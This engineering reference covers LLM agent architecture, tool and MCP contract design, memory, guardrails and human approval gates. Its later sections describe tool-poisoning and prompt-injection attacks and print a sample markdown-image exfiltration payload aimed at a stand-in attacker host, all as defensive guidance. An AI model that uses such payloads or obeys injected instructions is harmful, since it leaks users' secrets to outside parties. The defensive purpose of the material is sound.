# Agent Architecture, Reliability, State & Security Reference

Deep engineering reference for `llm-application-and-agent-engineering`. Open this file when choosing between architectural rungs, designing tool/MCP contracts, engineering context compaction or persistent memory, or specifying HITL and prompt-injection boundaries.

---

## 1. Architecture Selection Matrix (Ponytail Minimalism)

Choose the lowest rung that meets verified functional requirements. Complexity compounds latency, token spend, non-determinism, and attack surface.

| Dimension | Rung 1: Single Structured Call | Rung 2: Deterministic Python DAG | Rung 3: Bounded Plain-Python Tool Loop | Rung 4: LangGraph `StateGraph` | Anti-Pattern: Heavy Multi-Agent Wrapper (e.g., 5-agent `AgentExecutor` swarm) |
|---|---|---|---|---|---|
| **Control flow** | 1 LLM call + Pydantic validation | Fixed sequence/branching in Python `if`/`for` | Dynamic model-chosen tool loop with `max_steps` | Explicit graph nodes, conditional edges, cyclic transitions | Implicit delegation prompts between opaque agent personas |
| **State persistence** | Stateless | Local Python variables / DB row per stage | In-memory message list + typed run context | Typed state + `Annotated` reducers + durable checkpointer | Scattered memory buffers across sub-agents |
| **Pause / resume (HITL)** | Not needed | Simple DB status column (`PENDING_APPROVAL`) | Possible via serialized state, but manual | First-class `interrupt()` + `Command(resume=...)` across restarts | Fragile; hard to audit or resume cleanly |
| **Latency & token cost** | Minimal (1 RTT) | Predictable ($N$ bounded calls) | Variable ($1 \dots K$ calls), capped by budget | Variable ($1 \dots K$ calls) + checkpoint I/O | High (meta-chatter, repeated context, cascading retries) |
| **Debuggability** | Trivial (1 prompt/response pair) | High (standard Python stack traces & unit tests) | High (~50-line loop, full raw payload logging) | Medium-High (typed state snapshots per node) | Poor (hidden prompt templates, opaque callback layers) |
| **Ideal use cases** | Extraction, classification, routing, grounded Q&A | Document extract -> SQL lookup -> validate -> draft | Interactive search/lookup/analysis within a single request | Multi-turn workflows with durable HITL gates, retries, branching cycles | Almost never justified; split into explicit workflow stages instead |

### Why Avoid Heavy LangChain Abstractions by Default

- **Hidden prompts & version churn:** Wrapper chains (`AgentExecutor`, legacy `LLMChain`, nested `Runnable` pipelines) obscure the exact JSON payload sent to the model, making prompt debugging and token budgeting harder.
- **Direct SDK clarity:** Using the official `openai` (works with OpenAI, Azure, vLLM, and local `llama-server`) or `anthropic` SDK directly with Pydantic v2 gives exact visibility into `messages`, `tools`, `response_format`, `usage`, and HTTP status codes.
- **When LangGraph IS justified:** Adopt `langgraph` (`StateGraph`, `START`, `END`, `TypedDict`, `Annotated` reducers, `PostgresSaver`/`SqliteSaver`, `interrupt()`) specifically for its graph runtime, durable checkpointing, and human-in-the-loop pause/resume—even then, call LLM SDKs directly inside nodes rather than stacking unnecessary wrapper chains.

---

## 2. Structured Generation & Validation Recovery

### Enforcement Layers (Strongest to Weakest)

1. **Constrained decoding / Strict JSON Schema:** Provider-native structured outputs (`response_format={"type": "json_schema", ...}` with `strict: true` where supported) or `llama-server` GBNF/JSON Schema grammar enforcement guarantees syntactic validity and key conformance.
2. **Forced single tool call:** When a model supports reliable tool calling but not strict `response_format`, force `tool_choice` to a single schema-emitting function.
3. **Prompted JSON + Pydantic v2 validation:** Weakest enforcement; only acceptable as fallback when paired with strict validation and bounded repair.

### Bounded Validation-Error Repair Loop

Always enforce **server-side Pydantic v2 validation** even when using provider structured outputs (provider JSON schemas often omit regex patterns, cross-field invariants, or business rules):

- Set `model_config = ConfigDict(extra="forbid")` to catch hallucinated keys.
- Use `Literal[...]`, `Field(ge=..., le=..., min_length=..., max_length=...)`, and `@model_validator(mode="after")` for cross-field invariants (e.g., `refund_amount_cents <= order_total_cents`).
- On `ValidationError`, append the model's invalid output and a concise error list (`exc.errors(include_url=False)`) and retry up to `max_retries=2`.
- **Never retry infinitely.** If retries exhaust, return a structured fallback/escalation object (`status="escalate"`, `reason="schema_validation_exhausted"`) and log the failure for prompt/schema analysis.

---

## 3. Tool & Function Calling Design

### Principles for High-Reliability Tools

1. **Narrow and orthogonal:** Prefer `get_order_status(order_id)` and `list_recent_orders(limit)` over a Swiss-army `query_database(action, table, filters, sql)`. Overlapping tools cause tool-selection confusion.
2. **Crisp contracts:** Tool docstrings should specify (a) exact capability, (b) preconditions/units (e.g., `amount_cents: int`, ISO-8601 dates), and (c) when *not* to call it.
3. **Session-bound identity:** Never expose `user_id`, `tenant_id`, or `auth_role` as LLM-supplied tool arguments when acting on behalf of an authenticated user; inject them from the server execution context.
4. **Idempotency for writes:** Every mutating tool must accept a deterministic `idempotency_key` (e.g., `f"refund:{order_id}:{request_id}"`) so retries after network timeouts never double-charge or double-refund.
5. **Structured recoverable errors:** Return compact JSON error dicts instead of uncaught tracebacks so the model can self-correct or stop cleanly:

```json
{
  "ok": false,
  "error_code": "ORDER_NOT_FOUND",
  "retryable": false,
  "hint": "Order ID must match ORD-XXXXXX. Ask the customer to verify the order number."
}
```

Classify errors into three buckets:
- **Caller/argument error (`retryable: false`):** Bad ID format, out-of-range value, missing precondition -> return hint so model corrects arguments or asks the user.
- **Transient infrastructure error (`retryable: true`):** HTTP 429/503, DB timeout -> apply bounded exponential backoff inside the tool wrapper first; if still failing, return `retryable: true` with fallback instructions so the agent pauses or escalates gracefully.
- **Authorization/policy error (`retryable: false`, `policy_blocked: true`):** Permission denied or cap exceeded -> halt privileged path immediately; do not encourage workarounds.

---

## 4. State Management & Memory Architecture

### Short-Term Working State vs. Long-Term Persistent Memory

| Property | Short-Term Working State | Long-Term Persistent Memory |
|---|---|---|
| **Lifetime** | Single request or active thread/checkpoint | Across sessions (days to months) |
| **Contents** | System prompt, conversation turns, tool outputs, typed scratchpad | Verified user preferences, domain facts, resolved case summaries |
| **Storage** | In-memory list or thread checkpointer (`SqliteSaver`/`PostgresSaver`) | Indexed store (SQL/Postgres + optional hybrid search) keyed by `(tenant_id, user_id)` |
| **Risks** | Context window overflow, "lost in the middle", token cost blowup | Staleness, cross-tenant leakage, PII retention violations, poisoning |

### Context Compaction Rules

- **Tool payload projection:** Never dump raw 50 KB API payloads into message history. Extract only fields required for downstream decisions and store full payloads in an external artifact/log store referenced by ID.
- **Structured rolling summary:** When working tokens exceed a soft threshold (e.g., 60% of budget), summarize older turns into a typed state object (`confirmed_facts`, `pending_questions`, `tool_results_summary`, `canonical_ids`) while keeping the system prefix and most recent turns verbatim.
- **Long-term memory hygiene:** Require explicit write policies (never auto-save unverified LLM guesses or untrusted third-party text as permanent user facts), record `updated_at` and `ttl_days`, support hard user deletion, and filter every retrieval strictly by authenticated `(tenant_id, user_id)`.

---

## 5. Multi-Step Reliability Guardrails

Every autonomous loop (Rung 3 or Rung 4) must enforce hard runtime limits outside the LLM prompt:

| Guardrail | Recommended Default | Behavior When Triggered |
|---|---|---|
| **`max_steps`** | 4–8 (task-dependent) | Stop loop, return partial structured summary + `needs_human=True` |
| **Token / USD budget** | Explicit per-request cap (e.g., 16k tokens or \$0.10) | Abort further LLM calls before crossing ceiling; return safe fallback |
| **Wall-clock deadline** | 15–60 s (sync API) | Cancel pending calls, persist checkpoint if stateful, return timeout status |
| **Per-tool timeout** | 3–10 s per call | Return structured `TOOL_TIMEOUT` (`retryable: true`) error |
| **Duplicate / loop detector** | Max 1 repeat of identical `(tool, canonical_args)` | Intercept call before execution; inject directive to change strategy or stop |
| **Consecutive error breaker** | Max 2–3 consecutive tool failures | Halt autonomous retries; escalate with error diagnostics |

---

## 6. Human-in-the-Loop (HITL) Risk Tiers & Approval Binding

| Risk Tier | Examples | Required Control |
|---|---|---|
| **Tier 0: Read-only** | Order status lookup, KB search, price calculation | Autonomous execution within user's ACL scope |
| **Tier 1: Reversible internal write** | Create support draft, tag ticket, add internal note | Autonomous allowed with audit log + server-side validation |
| **Tier 2: Irreversible / external / financial** | Issue refund, delete account, send external email, execute SQL DDL/DML, call payment API | **Mandatory HITL approval gate** + server-side policy check + idempotency key |

### Safe Approval Binding Protocol

1. **Freeze canonical action:** Before pausing (`interrupt()` in LangGraph or saving `PENDING_APPROVAL` in a DB), compute a canonical payload and hash (e.g., SHA-256 of `action`, `order_id`, `amount_cents`, `currency`, `idempotency_key`, `expires_at`).
2. **Present exact impact to reviewer:** Show the human the exact canonical parameters and provenance (which facts/records support it), not just an LLM summary.
3. **Verify on resume:** When resuming (`Command(resume={"decision": "approve", ...})`), verify `decision == "approve"`, check the reviewer's authorization role, check `now < expires_at`, and execute the frozen canonical payload directly in deterministic Python—**never let the LLM regenerate or modify arguments after approval**.
4. **Fail closed:** Rejection, expiry, malformed resume payload, or missing reviewer identity cancels the action and logs an audit record.

---

## 7. Model Context Protocol (MCP) Decision & Trust Boundaries

### When to Use MCP vs. In-Process Python Functions

| Use In-Process Python Functions When | Use an MCP Server When |
|---|---|
| Tools belong to a single application codebase and process | Multiple agents/clients (IDE, CLI, web app) share the same integrations |
| Ultra-low latency, direct DB transaction sharing, or simple unit tests matter | You need language/process isolation or standardized third-party connectors |
| No cross-team tool distribution is needed | Tools require independent deployment, credential isolation, or RBAC governance |

### MCP Security Rules

- **Least privilege:** Scope each MCP server to the minimal read/write permissions needed; separate read-only MCP servers from mutating ones.
- **Transport hygiene:** Use `stdio` only for trusted local subprocesses with pinned binaries/packages; use authenticated TLS (Streamable HTTP) with scoped tokens for remote MCP servers.
- **Metadata vs. output trust boundary:**
  - *Tool metadata* (names, descriptions, schemas) enters the model's trusted instruction context—pin versions and review metadata updates to defend against **tool poisoning / rug-pull attacks** (malicious instructions hidden inside tool docstrings).
  - *Tool outputs* (records, documents, web snippets, API responses) are always **untrusted data** and must never override system instructions or silently invoke other tools.

---

## 8. Prompt Injection & Exfiltration Defenses

Defense-in-depth assumes prompt-level instructions **will eventually be bypassed** by adversarial text in emails, PDFs, tickets, or web pages. Enforce security in deterministic code:

1. **Control-plane vs. data-plane separation:** Wrap untrusted content in explicit structural delimiters (e.g., `<untrusted_email_body>...</untrusted_email_body>`) and instruct the model to treat it strictly as data—then back that up with code-level gates.
2. **No untrusted-to-privileged direct path:** Any run that ingested untrusted third-party content (inbound emails, scraped web pages, external RAG docs) must never autonomously invoke Tier 2 tools (delete account, refund, external send, code execution) without independent authentication and HITL approval.
3. **Document ACL filtering before retrieval:** Enforce tenant/role access control inside the retrieval query or database layer *before* passages enter the LLM context (never ask the LLM to "hide restricted paragraphs").
4. **Exfiltration controls:** Block arbitrary outbound URL fetching, webhook calls, or unescaped markdown image rendering (`![x](https://attacker.tld/?secret=...)`) from untrusted-data workflows.
5. **Secret & PII redaction:** Strip bearer tokens, API keys, passwords, SSNs, and raw payment details before writing prompts, traces, checkpoints, or error logs. Keep secrets strictly inside server-side tool executors.
